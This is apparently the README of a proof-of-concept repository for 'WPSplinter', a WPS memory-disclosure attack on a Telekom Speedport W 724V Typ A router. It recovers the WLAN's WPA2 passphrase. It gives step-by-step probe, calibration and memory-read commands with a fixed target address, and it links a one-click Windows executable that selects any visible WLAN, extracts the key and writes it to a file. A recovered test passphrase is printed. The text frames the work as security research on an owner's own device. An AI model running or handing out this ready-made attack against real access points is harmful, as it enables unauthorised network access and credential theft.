# Speedport W 724V Typ A WPSplinter proof of concept

This repository records a live WPSplinter memory disclosure on an owner-controlled Telekom Speedport W 724V Typ A running firmware `05011603.05.028`. Two separate 512-byte reads from the router's WPS process contained the WLAN's `WPA2-PSK` record and the test passphrase `9647904684063022`. The extracted value exactly matched the key the owner supplied independently. A real 802.11 PCAP of the second successful read is included, along with a PCAP of an earlier unresponsive WPS session. A later 768-byte read on firmware `05011603.06.003` was verified locally but its capture is not published here.

**Observed outcome:** WPS fragment responses, a calibration memory leak, and recovery of this router's WPA2-PSK. The evidence does not establish code execution or a CVE assignment. The separate Speedport W 723V Typ A study is outside this repository.

## Repository contents

| Path | Purpose |
| --- | --- |
| `captures/calibration-state-2795.bin` | Two live WPS response payloads, concatenated in receive order. |
| `captures/wps-context-0044d158-512.bin` | Live 512-byte read from address `0x0044d158`; contains the recovered key. |
| `captures/wps-context-0044d158-recapture-512.bin` | Second live 512-byte read after a router reboot. |
| `captures/w724-wps-live-read-20261204.pcap` | Actual 802.11 monitor capture of the successful second read; one frame contains the exact 512-byte payload above. |
| `captures/w724-wps-no-start-20261204.pcap` | Earlier genuine capture of an unresponsive WPS session; no memory read completed. |
| `evidence/manifest.json` | Target details, capture times, lengths, SHA-256 hashes, and known test key. |
| `evidence/live-session.md` | Chronological observations, commands, and limitations. |
| `tools/verify_evidence.py` | Offline integrity and PSK verification using Python's standard library. |
| `tools/read_memory.py` | Small CLI for a new one-shot WPS memory read. |
| `tools/capture_live_pcap.py` | Record a new WPS session on a second USB adapter as libpcap linktype 105. |
| `tools/portable_experiment.py`, `tools/interactive_menu.py`, `tools/portable_core.py`, `tools/adapter_discovery.py` | Interactive WLAN selection, automatic USB adapter discovery, evidence verification, and `psk.txt` output. |
| `portable_w724.spec` | Reproducible PyInstaller one-file Windows build. |
| `tests/test_portable_core.py` | Offline tests for changed passphrases, PCAP linkage, and output location. |
| `tools/probe_*.py`, `tools/wifit3_wpsplinter.py` | Wi-Fi discovery, identity, capability, state, calibration, and carrier code. |

The `.bin` files are the actual received payload bytes, not reconstructed examples. The `.pcap` files are actual frames received by the dedicated monitor adapter, not synthesized from the binaries. They intentionally remain tracked by Git. They may contain network credentials; this is a disposable router and the owner explicitly approved their inclusion.

## Verify the published evidence offline

Requires Python 3.11 or newer. No radio or external package is needed:

```powershell
python tools/verify_evidence.py
```

The script checks every included capture against the hashes and sizes in the manifest, reads the calibration fields, locates the `WPA2-PSK` marker in both context reads, and compares the unique 16-digit value at offset 473 to the known test key. This verifies consistency of the provided files; SHA-256 alone does not independently attest to how the radio session was performed.

For each included PCAP, the same script also checks the libpcap header, all record boundaries, the target BSSID, and the EAPOL/EAP frame count. For the successful read, it confirms that one received frame embeds the exact 512 bytes saved separately in the linked `.bin` file.

## Portable Windows executable (wifit3 v0.7.5)

Download the single-file `WPSplinter-W724V.exe` and its SHA-256 checksum from the [wifit3 v0.7.5 GitHub Release](https://github.com/DensenDeluxe/WPSplinter-Speedport-W-724-TYP-A-POC/releases/tag/w724v-wifit3-v0.7.5). The EXE is a Windows x64 build from this repository; it is distributed as a release asset because it exceeds the normal web upload limit, not committed to Git. The build pins [wifit3 v0.7.5](https://github.com/derv82/wifit3/releases/tag/v0.7.5) to commit `16649998f27e1415c221c4ceadcb54b2035c2c90` and packages every `wifit3.chips` driver module plus its data and the libusb DLL.

Double-click the EXE after your W 724V Typ A WLAN is visible. Its English menu scans 2.4 GHz WLANs, lets you select **your own router regardless of its BSSID or SSID**, and requires confirmation before transmitting. A beacon alone does not reliably identify the hardware model, so the owner must check the device label. On a verified live memory read, the program prints the recovered passphrase and writes UTF-8 `psk.txt` beside the EXE. Each attempt stores `runs/<timestamp>/wps-session.pcap`, `wps-context.bin`, `session.log`, and `result.json` beside it. No expected passphrase is embedded in the EXE. A failed run leaves an existing `psk.txt` unchanged.

Adapter selection is based on the capabilities reported by wifit3 v0.7.5, not a hard-coded list of chipsets. The program switches supported ZeroCD USB adapters to Wi-Fi mode, then tries available adapters with active monitor support and the target channel for transmission, plus a **different** adapter for the independent capture. It skips adapters that cannot open and tries other eligible ones in automatic mode. This covers all compatible cards recognized by the bundled wifit3 release; it cannot make a card with missing WPS auto-ACK, poor RX, an unsuitable USB driver binding, or no support for the target channel work. Check [wifit3's v0.7.5 hardware matrix](https://github.com/derv82/wifit3/blob/v0.7.5/docs/SUPPORTED-HARDWARE.md). The EXE needs no Python or package installation, but Windows must already allow wifit3/libusb to open the USB radios; some machines require a one-time driver binding. The laptop's ordinary Windows WLAN connection is not used as a wifit3 radio.

`WPSplinter-W724V.exe --version` identifies the bundled release. `--self-test` lists connected wifit3 adapters and opens an eligible pair without sending WPS frames. `--menu-preview` scans and confirms a selection without WPS transmission; `--no-menu` skips selection for scripted use; `--no-pause` skips the final Enter prompt. `--recover-run <runs/timestamp>` verifies a saved capture and writes `psk.txt` without transmitting again. See `--help` for address, target, adapter, and timing overrides. The default 768-byte read covers the full passphrase field, including a 63-byte value.

To reproduce the Windows build locally with Python 3.11:

```powershell
py -3.11 -m venv .venv
.\.venv\Scripts\python.exe -m pip install "git+https://github.com/derv82/wifit3.git@16649998f27e1415c221c4ceadcb54b2035c2c90" PyInstaller==6.21.0 pytest
.\.venv\Scripts\python.exe -m pytest -q tests
.\.venv\Scripts\python.exe -m PyInstaller --clean --noconfirm portable_w724.spec
.\dist\WPSplinter-W724V.exe --version
```

**Firmware `05011603.06.003`:** After an intermittent USB access-denied error was isolated to `wlan0`, a direct 768-byte WPS memory read from the same address `0x0044d158` succeeded on the updated router. The returned payload contains one well-formed 50-character PSK record at the same offset as firmware `05011603.05.028`; its exact bytes were verified inside the simultaneous 802.11 PCAP. These newer captures remain local in `dist/diagnostics/` and are not part of the published evidence set. The earlier published `.05.028` captures remain unchanged. The executable does not infer a firmware version or Broadcom chipset from a beacon, and it does not search arbitrary memory addresses if the known profile fails.

On 6 December 2026, the v0.7.5 standalone EXE was run through its interactive menu against that same updated unit. The live run recovered its current 50-character key and wrote `psk.txt`. It automatically skipped an access-denied MT7925AU, used MT7601U for WPS transmission and RTL8821CU for the independent capture, and verified the exact 768-byte memory reply inside a PCAP containing 85 target frames. That run remains local in `dist/runs/`; the published release contains the EXE, not this run's key or capture.

**Other W 724V Typ A units and firmware:** The executable uses `0x0044d158` as its default read address for every selected W 724V Typ A. This is a working assumption based on the two firmware versions tested on one physical unit, not proof that every firmware or device has the same process memory layout. If a valid memory reply lacks a unique `WPA2-PSK` record, the run fails without changing `psk.txt`. Use `--address` only with a separately verified address; the executable does not calibrate or search memory automatically.

## Repeat the live probe

These live tools import [wifit3](https://github.com/derv82/wifit3) rather than vendoring its GPL-2.0-only code. The original recorded experiment used commit `b982e6bae544857909b488f6bb7f586a6b9bcb95` on Windows. The portable build uses v0.7.5 commit `16649998f27e1415c221c4ceadcb54b2035c2c90`. For a fresh checkout, run the following in PowerShell from this repository's root (skip `git clone` if the sibling `wifit3` directory already exists):

```powershell
git clone https://github.com/derv82/wifit3.git ..\wifit3
git -C ..\wifit3 checkout 16649998f27e1415c221c4ceadcb54b2035c2c90
py -3.11 -m venv .venv
.\.venv\Scripts\python.exe -m pip install -e ..\wifit3
```

Use `.\.venv\Scripts\python.exe` in place of `python` below. These commands start from this repository's root:

```powershell
python tools/probe_scan.py --ssid WLAN-8YUCCZ --channels 1
python tools/probe_identity.py 58:2a:f7:da:51:83 --ssid WLAN-8YUCCZ --channel 1
python tools/probe_cap.py 58:2a:f7:da:51:83 --ssid WLAN-8YUCCZ --channel 1 --declared 0xFFFF
python tools/probe_calibrate.py 58:2a:f7:da:51:83 --ssid WLAN-8YUCCZ --channel 1 --low-byte 0xc0 --frag-size-value 4193 --leak-frames 2 --hexdump 0 --wait 6
```

After the router has restarted and its WLAN is visible again, the observed one-shot context read can be attempted with:

```powershell
python tools/read_memory.py 58:2a:f7:da:51:83 --ssid WLAN-8YUCCZ --channel 1 --card wlan0 --address 0x44d158 --length 512 --wait 8
```

This is a firmware and session specific example, not a generic address for every W 724V. WPS may become unresponsive after malformed fragment tests; the recorded successful read followed a router restart. The tools write new files into `captures/`; avoid overwriting the two published evidence files.

To record a new attempt on a separate monitor adapter:

```powershell
python tools/capture_live_pcap.py 58:2a:f7:da:51:83 --ssid WLAN-8YUCCZ --channel 1 --capture-card wlan1 --transmit-card wlan0 --mode leak --address 0x44d158 --length 512 --out captures/new-session.pcap --raw-out captures/new-context.bin
```

The first live PCAP, `w724-wps-no-start-20261204.pcap`, contains 189 genuine target frames (11 EAPOL/EAP). It was recorded after the earlier successful memory read, when the router no longer sent `WSC_START`. It is explicitly an incomplete attempt. After another router reboot, `w724-wps-live-read-20261204.pcap` captured a successful second read: 86 target frames, 10 EAPOL/EAP frames, and the entire 512-byte context in one received frame.

## Interpretation and provenance

The background technique is described in [Quentin Kaiser's Broadcom WPS research](https://qkaiser.github.io/broadcom-wps/). The research page lists the Speedport W 723V and W 724V families but does not assign a CVE to this result. This repository reports the particular firmware and device tested here, with no claim about other releases.

The copied probe modules originated from [WPSplinter-Technicolor-Ubee-PoC](https://github.com/beograd011exe/WPSplinter-Technicolor-Ubee-PoC), commit `1be958bdbb7f082ad834d7a9fccd6a330ad284eb`. Its MIT license and copyright notice are preserved in `LICENSE`. The `read_memory.py` and `verify_evidence.py` wrappers, manifest, and session notes were added for this focused case study. The radio stack is an external dependency, licensed separately.

Use the live commands only on access points you own or are authorized to test.
